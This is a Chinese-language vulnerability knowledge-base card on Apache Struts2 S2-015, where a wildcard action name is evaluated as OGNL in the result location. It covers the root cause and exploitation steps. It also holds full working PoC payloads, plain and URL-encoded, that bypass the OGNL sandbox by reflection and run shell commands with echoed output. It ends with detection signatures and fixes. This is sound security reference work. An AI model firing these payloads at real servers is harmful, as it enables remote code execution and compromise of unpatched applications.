---
id: web-java-framework-struts2-s2-015-wildcard-result-ognl-rce
title: Struts2 S2-015：通配符 action `*` + result `/{1}.jsp` 把 action 名带入 StrutsResultSupport.conditionalParse 二次 OGNL 求值 RCE
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-015-wildcard-result-ognl-rce
tags:
- java
- struts2
- ognl
- expression-injection
- rce
- sandbox-bypass
- reflection
- s2-015
cve:
- CVE-2013-2134
- CVE-2013-2135
severity: critical
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T10:51:04+08:00'
  notes: 已对照原文及12张图核对：通配符 action * + result /{1}.jsp 配置、conditionalParse:198→execute:185 堆栈、反射改 final allowStaticMethodAccess payload 与 uid 回显截图一致；原文未写 CVE 编号，CVE-2013-2134/2135 为公开对应关系；原文版本区间为演示环境版本且原文声明与漏洞影响范围不对应，已 clear affected_versions；未实机复现。
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-015-wildcard-result-ognl-rce/
draft: false
kb_aliases:
- S2-015
- CVE-2013-2134
- CVE-2013-2135
- Struts2 通配符 action OGNL 注入
- StrutsResultSupport conditionalParse OGNL
- result location 二次求值
- 通配符 result 二次 OGNL 求值
---

## 一句话结论

struts.xml 用通配符 `<action name="*">` 且 `<result>/{1}.jsp</result>` 把 URL 中匹配 `*` 的 action 名拼进 result location 时，`StrutsResultSupport.execute` 会先对 location 调 `conditionalParse` → `TextParseUtil.translateVariables`，把其中的 `${...}` 当 OGNL 表达式求值；攻击者在 action 名位置放 `${...}.action` 即可执行命令，2.3.14.2+ 需先用反射改写 final 的 `_memberAccess.allowStaticMethodAccess`（S2-015）。

## 原理

- 典型配置（原文示例）：

  ```xml
  <package name="S2-015" extends="struts-default">
      <action name="*" class="com.demo.action.PageAction">
          <result>/{1}.jsp</result>
      </action>
  </package>
  ```

  访问任意 `xxx.action` 都匹配 `*`，`{1}` 取值为 URL 里的 action 名（如 `others.action` → `/others.jsp`），页面返回统一内容。
- 结果处理阶段：`StrutsResultSupport.execute(ActionInvocation)` 先 `this.lastFinalLocation = this.conditionalParse(this.location, invocation)`，再 `doExecute`。`conditionalParse` 调 `TextParseUtil.translateVariables(param, invocation.getStack(), ...)`，由 `OgnlTextParser.evaluate` 对 location 字符串中的 `${...}` 做 OGNL 求值。调试堆栈：`OgnlTextParser.evaluate → TextParseUtil.translateVariables → conditionalParse:198 → execute:185, StrutsResultSupport → executeResult:371, DefaultActionInvocation`。
- 因为 `{1}` 由 URL 的 action 名填充，攻击者控制了 location 中被求值的 `${...}` 内容——名字先被通配符捕获、再进入 OGNL 解析，这就是"二次求值"；断点显示 `this.location = "/${...}.jsp"`。
- OGNL 沙箱与绕过：2.3.14.2 的 diff 把 `SecurityMemberAccess.allowStaticMethodAccess` 改为 `final` 并删除 `setAllowStaticMethodAccess`，`#_memberAccess["allowStaticMethodAccess"]=true` 直接赋值失效。但 OGNL 可调用 Java 反射：`#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),#f.setAccessible(true),#f.set(#_memberAccess,true)` 修改该 final 实例字段（Java 反射在 setAccessible(true) 后可写 non-static final 字段，原文用 `public final char[] value2` 的示例类验证），随后 `@java.lang.Runtime@getRuntime().exec('id')` 等静态方法恢复可用。
- 回显：`@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())` 把命令输出转成字符串，作为 `${...}` 的求值结果替换回 location，出现在响应/错误页中。
- `#context['xwork.MethodAccessor.denyMethodExecution']=false` 在原文测试环境中本身就已是 false（调试变量与 context 键值均为 "false"），可省略；若目标为 true 仍需先置 false。

## 触发条件

- struts.xml 中存在通配符 action（如 `name="*"`）且 result location 引用了匹配组（如 `/{1}.jsp`）；
- 请求能到达该 action（默认 `.action` 后缀）；
- 版本处于 `allowStaticMethodAccess` 为 final 的阶段（原文节标题 struts2-2.3.14.1–struts2-2.3.20），运行时反射可 `setAccessible(true)` 改写 non-static final 字段；
- OGNL 能访问 `#_memberAccess` 与反射 API（`getClass`/`getDeclaredField`/`setAccessible`）。

## 利用步骤

1. 探测通配符 action：访问任意不存在的 `任意名.action` 都返回同一页面（原文 `others.action` 返回 "Try some actions name you want"），说明 `name="*"` 模式。
2. 把 OGNL 表达式放在 action 名位置，形如 `/${OGNL}.action`，对整个路径做 URL 编码。
3. 表达式：先用反射 `#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess')` + `setAccessible(true)` + `set(#_memberAccess,true)` 打开静态方法开关，再 `@java.lang.Runtime@getRuntime().exec('id')` 并用 `IOUtils.toString` 回显。
4. 若回的报错/页面正文出现命令输出（如 `uid=...`），即确认 RCE；可换 `whoami`/写文件等。
5. 若 `xwork.MethodAccessor.denyMethodExecution` 为 true，在表达式开头补 `#context['xwork.MethodAccessor.denyMethodExecution']=false`。

## PoC

原文完整 payload（请求路径片段，URL 编码后发送）：

```text
/${#context['xwork.MethodAccessor.denyMethodExecution']=false,#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),#f.setAccessible(true),#f.set(#_memberAccess,true),@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())}.action
```

实测省略版（`denyMethodExecution` 本已为 false）：

```text
/${#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),#f.setAccessible(true),#f.set(#_memberAccess,true),@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())}.action
```

URL 编码形式（原文浏览器请求示意）：

```text
%24%7B%23f%3D%23_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess')%2C%23f.setAccessible(true)%2C%23f.set(%23_memberAccess%2Ctrue)%2C%40org.apache.commons.io.IOUtils%40toString(%40java.lang.Runtime%40getRuntime().exec('id').getInputStream())%7D.action
```

响应信息中出现命令输出，如 `uid=501(...) gid=20(staff) groups=...` 拼接 `.jsp`。

反射改写 final 字段的验证代码（原文示例）：

```java
public final char[] value2 = new char[]{'a','b','c','d','e','f'};
Field field = Test.class.getDeclaredField("value2");
field.setAccessible(true);
field.set(this, new char[]{'1','2','3'});   // final 实例字段被成功改写
```

## 变体与关联

- **版本匹配旧卡**：[[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]] 仅在 2.0.11.2 资产中提及 S2-015/S2-016 版本区间，未给出本利用链；本卡给出 `conditionalParse` 求值链与反射 payload。
- **同一求值 sink 的不同入口**：[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]] 同经 `conditionalParse → translateVariables`，入口是 alwaysSelectFullNamespace 下的 URL namespace；本卡入口是通配符 action 名 → result location `{1}`。
- **沙箱绕过**：[[web-java-framework-struts2-allowstaticmethodaccess-final-reflection-bypass]]（final 字段反射改写通用卡）；前代直接赋值见 [[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]；后继 excludedClasses 沙箱见 [[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]。
- **关联注入点**：[[web-java-framework-struts2-s2-013-includeparams-ognl-rce]]（同文另一入口，标签 includeParams）。
- 变体：其他继承 `StrutsResultSupport` 的 result 类型（默认 dispatcher 等）同样经 `conditionalParse` 解析 location；回显可换 `IOUtils.copy` 写 response 输出流或写文件。

## 检测与防御

- 升级到修复 S2-015 的 Struts2 版本；不要写 `<action name="*">` 且 `<result>/{1}.jsp</result>` 这类把通配符匹配值嵌进 result location 的配置，改为固定 result 或对匹配值白名单枚举。
- 检测：请求路径/action 名中出现 `${`、`%24%7B`、`_memberAccess`、`getDeclaredField`、`setAccessible`、`allowStaticMethodAccess`、`@java.lang.Runtime@`、`IOUtils` 等特征；监控 `StrutsResultSupport.conditionalParse → TextParseUtil.translateVariables → OgnlTextParser.evaluate` 对含用户输入的 location 求值。
- 纵深：容器最小权限、禁子进程；对 OGNL 求值调用栈做 RASP 监控；WAF 仅为补充。
